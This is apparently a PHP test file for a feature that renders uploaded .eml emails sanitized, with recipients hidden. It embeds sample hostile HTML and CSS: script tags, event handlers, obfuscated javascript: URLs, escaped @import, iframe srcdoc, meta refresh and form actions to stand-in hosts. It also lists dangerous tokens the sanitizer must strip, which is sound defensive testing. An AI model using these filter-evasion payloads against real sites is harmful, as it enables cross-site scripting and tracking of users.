<?php

use App\Domain\Canvases\Email\EmailHtmlSanitizer;
use App\Domain\Canvases\Email\EmlParser;
use App\Models\Canvas;
use App\Models\CanvasShareLink;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use Inertia\Testing\AssertableInertia as Assert;

/** ADR-010: email canvases from .eml uploads, rendered sanitized; recipients never shown. */
beforeEach(fn () => Storage::fake('local'));

const PIXEL_PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAYAAABytg0kAAAAFklEQVR42mNk+M9Qz0AEYBxVSF+FAP0HCAHZlVrnAAAAAElFTkSuQmCC';

function newsletterEml(string $subject = 'Spring menu', string $heading = 'Café news'): string
{
    $html = str_replace("\r\n", "\n", quoted_printable_encode(mb_convert_encoding(
        '<html><head><style>@import url(https://evil.example/x.css); h1{color:red;background:url(https://track.example/p.gif)}</style>'
        .'<script>alert(1)</script></head><body onload="alert(2)"><h1>'.$heading.'</h1>'
        .'<img src="cid:logo@cafe" alt="logo"><img src="https://track.example/pixel.gif" width="1">'
        .'<a href="javascript:alert(3)">bad</a> <a href="https://cafe.example/menu">menu</a>'
        .'<form action="https://evil.example"><input name="pw"></form><iframe src="https://evil.example"></iframe></body></html>',
        'ISO-8859-1',
        'UTF-8',
    )));
    $raw = <<<EML
From: =?UTF-8?B?Q2Fmw6kgVGVhbQ==?= <news@cafe.example>
To: secret.person@example.org
Cc: other.secret@example.org
Subject: {$subject}
Date: Thu, 19 Nov 2026 10:00:00 +0000
MIME-Version: 1.0
Content-Type: multipart/related; boundary="REL"

--REL
Content-Type: multipart/alternative; boundary="ALT"

--ALT
Content-Type: text/plain; charset=utf-8

Plain version
--ALT
Content-Type: text/html; charset=iso-8859-1
Content-Transfer-Encoding: quoted-printable

{$html}
--ALT--
--REL
Content-Type: image/png
Content-Transfer-Encoding: base64
Content-ID: <logo@cafe>

EML.PIXEL_PNG."\n--REL--\n";

    return str_replace("\n", "\r\n", $raw);
}

function uploadEmail($test, $user, $workspace, string $raw, string $name = 'newsletter.eml')
{
    return $test->actingAs($user)->post(route('workspaces.canvases.upload', $workspace->public_id), [
        'file' => UploadedFile::fake()->createWithContent($name, $raw),
    ]);
}

test('uploading a saved email creates an email canvas named after its subject', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();

    uploadEmail($this, $owner, $workspace, newsletterEml())->assertSessionHasNoErrors();

    $canvas = Canvas::query()->where('type', Canvas::TYPE_EMAIL)->sole();
    expect($canvas->title)->toBe('Spring menu')
        ->and($canvas->sourceAsset->mime_type)->toBe('message/rfc822')
        ->and($canvas->thumbnail_asset_id)->toBeNull();

    // Text that merely ends in .eml is not an email.
    uploadEmail($this, $owner, $workspace, "just some notes\nnothing else", 'notes.eml')->assertSessionHasErrors('file');
});

test('the email is served sanitized under a no-script, no-network policy; the original downloads as .eml', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();
    uploadEmail($this, $owner, $workspace, newsletterEml());
    $canvas = Canvas::query()->where('type', Canvas::TYPE_EMAIL)->sole();

    $response = $this->actingAs($owner)->get(route('canvases.asset', $canvas->public_id))->assertOk();
    $html = $response->streamedContent();
    $csp = $response->headers->get('Content-Security-Policy');

    expect($response->headers->get('Content-Type'))->toBe('text/html; charset=UTF-8')
        ->and($csp)->toContain("default-src 'none'")->toContain('img-src data:')->toContain('sandbox allow-same-origin')->not->toContain('allow-scripts')
        ->and($html)->toContain('<h1>Café news</h1>')
        ->toContain('src="data:image/png;base64,')
        ->toContain('href="https://cafe.example/menu" target="_blank" rel="noopener noreferrer"')
        ->not->toContain('<script')->not->toContain('onload')->not->toContain('javascript:')
        ->not->toContain('evil.example')->not->toContain('track.example')->not->toContain('<form')->not->toContain('<iframe')
        ->not->toContain('secret.person')->not->toContain('other.secret');

    $download = $this->actingAs($owner)->get(route('canvases.asset', [$canvas->public_id, 'download' => 1]))->assertOk();
    expect($download->headers->get('Content-Type'))->toBe('message/rfc822')
        ->and($download->headers->get('Content-Disposition'))->toStartWith('attachment');

    $this->actingAs(createOutsider())->get(route('canvases.asset', $canvas->public_id))->assertForbidden();
});

test('the review page shows subject, sender and date, never recipients', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();
    uploadEmail($this, $owner, $workspace, newsletterEml());
    $canvas = Canvas::query()->where('type', Canvas::TYPE_EMAIL)->sole();

    $response = $this->actingAs($owner)->get(route('canvases.review', $canvas->public_id))
        ->assertInertia(fn (Assert $page) => $page
            ->where('canvas.asset.kind', 'email')
            ->where('canvas.asset.email.subject', 'Spring menu')
            ->where('canvas.asset.email.fromName', 'Café Team')
            ->where('canvas.asset.email.fromAddress', 'news@cafe.example')
            ->where('canvas.asset.email.blockedImages', 1)
            ->where('canvas.asset.email.width', 760));
    expect($response->getContent())->not->toContain('secret.person')->not->toContain('other.secret');

    // Comments anchor like an image: normalized point on the rendered message.
    $this->actingAs($owner)->post(route('canvases.review.comment-threads.store', $canvas->public_id), [
        'body' => 'Make the heading smaller.',
        'anchor' => ['normalized' => ['x' => 0.4, 'y' => 0.1], 'viewport' => ['width' => 760, 'height' => 900], 'route' => ['path' => '/', 'title' => 'Spring menu']],
    ])->assertSessionHasNoErrors();
});

test('guests see the rendered email through their own link only', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();
    uploadEmail($this, $owner, $workspace, newsletterEml());
    $canvas = Canvas::query()->where('type', Canvas::TYPE_EMAIL)->sole();
    $canvas->forceFill(['guest_access_mode' => Canvas::GUEST_ACCESS_LINK])->save();
    CanvasShareLink::query()->create(['canvas_id' => $canvas->id, 'token_hash' => hash('sha256', 'mail-guest'), 'created_by_user_id' => $owner->id]);

    auth()->logout();
    $guest = $this->get('/guest/c/mail-guest/asset')->assertOk();
    expect($guest->streamedContent())->toContain('Café news')->not->toContain('secret.person');
    $page = $this->get('/guest/c/mail-guest')->assertInertia(fn (Assert $page) => $page->where('canvas.asset.email.subject', 'Spring menu'));
    expect($page->getContent())->not->toContain('secret.person');
});

test('plain-text emails are escaped, and a new version renders its own file', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();
    $plain = "From: ops@example.com\r\nSubject: Status\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nAll good <script>alert(1)</script>\r\n";
    uploadEmail($this, $owner, $workspace, $plain, 'status.eml')->assertSessionHasNoErrors();
    $canvas = Canvas::query()->where('type', Canvas::TYPE_EMAIL)->sole();

    $html = $this->actingAs($owner)->get(route('canvases.asset', $canvas->public_id))->streamedContent();
    expect($html)->toContain('All good &lt;script&gt;alert(1)&lt;/script&gt;')->not->toContain('<script>');

    $this->actingAs($owner)->post(route('canvases.versions.store', $canvas->public_id), [
        'file' => UploadedFile::fake()->createWithContent('v2.eml', newsletterEml('Status v2', 'Second draft')),
    ])->assertSessionHasNoErrors();

    expect($this->actingAs($owner)->get(route('canvases.asset', [$canvas->public_id, 'version' => 2]))->streamedContent())->toContain('Second draft')
        ->and($this->actingAs($owner)->get(route('canvases.asset', [$canvas->public_id, 'version' => 1]))->streamedContent())->toContain('All good');

    // A new version must be an email too.
    $this->actingAs($owner)->post(route('canvases.versions.store', $canvas->public_id), [
        'file' => UploadedFile::fake()->image('x.png', 10, 10),
    ])->assertSessionHasErrors('file');
});

test('the sanitizer removes script, event handlers, dangerous URLs and resource loading', function () {
    $hostile = <<<'HTML'
<img src=x onerror=alert(1)><a href="JaVaScRiPt:alert(1)">a</a><a href=" javascript:alert(1)">b</a>
<a href="data:text/html,<script>alert(1)</script>">c</a><div style="background:url(javascript:alert(1));color:red">d</div>
<style>@import 'https://x.example/a.css'; @\69mport 'https://x.example/c.css'; body{background:u\72l(https://x.example/b)} p{behavior:url(x.htc)} i{background-image:image-set("https://x.example/i.png" 1x)}</style>
<meta http-equiv="refresh" content="0;url=https://x.example"><base href="https://x.example/">
<svg><script>alert(1)</script></svg><math><mtext>m</mtext></math><object data="x.swf"></object>
<iframe srcdoc="<script>alert(1)</script>"></iframe><img srcset="https://x.example/a.png 1x">
<table background="https://x.example/bg.png"><tr><td>t</td></tr></table><form><button formaction="https://x.example">go</button></form>
<p>Keep <b>this</b> and <a href="mailto:hello@example.com">mail</a></p>
HTML;

    $clean = app(EmailHtmlSanitizer::class)->sanitize($hostile);
    $all = strtolower($clean['body'].$clean['styles']);

    foreach (['onerror', 'javascript', '<script', 'http-equiv', '<base', '<iframe', 'srcdoc', 'srcset', 'background="', '@import', 'x.example', '<svg', '<math', '<object', '<form', 'formaction', 'data:text', 'behavior'] as $needle) {
        expect($all)->not->toContain($needle);
    }
    expect($clean['body'])->toContain('<p>Keep <b>this</b> and <a href="mailto:hello@example.com" target="_blank" rel="noopener noreferrer">mail</a></p>')
        ->and($clean['body'])->toContain('style="background:none;color:red"');
});

test('the parser keeps only subject, sender, date and body; malformed input falls back safely', function () {
    $parser = app(EmlParser::class);
    $email = $parser->parse(newsletterEml());

    expect($email->subject)->toBe('Spring menu')
        ->and($email->fromName)->toBe('Café Team')
        ->and($email->fromAddress)->toBe('news@cafe.example')
        ->and($email->date?->toIso8601String())->toBe('2026-11-19T10:00:00+00:00')
        ->and($email->html)->toContain('Café news')
        ->and($email->text)->toContain('Plain version')
        ->and(array_keys($email->inlineImages))->toBe(['logo@cafe'])
        ->and(get_object_vars($email))->not->toHaveKeys(['to', 'cc', 'bcc']);

    expect($parser->looksLikeEmail('hello world'))->toBeFalse()
        ->and($parser->looksLikeEmail("Subject: Hi\n\nBody"))->toBeTrue();

    $broken = $parser->parse("Subject: Broken\nContent-Type: multipart/mixed\n\nno boundary here");
    expect($broken->subject)->toBe('Broken')->and($broken->html)->toBeNull();
});

test('the dashboard can filter to email canvases', function () {
    [$workspace, , , , $owner] = createCommentableCanvas();
    uploadEmail($this, $owner, $workspace, newsletterEml());

    $this->actingAs($owner)->get(route('dashboard', ['canvas_type' => 'email']))
        ->assertInertia(fn (Assert $page) => $page->where('canvasTypeFilter', 'email')
            ->where('unassignedCanvases.0.canvasType', 'email')
            ->has('unassignedCanvases', 1));
});
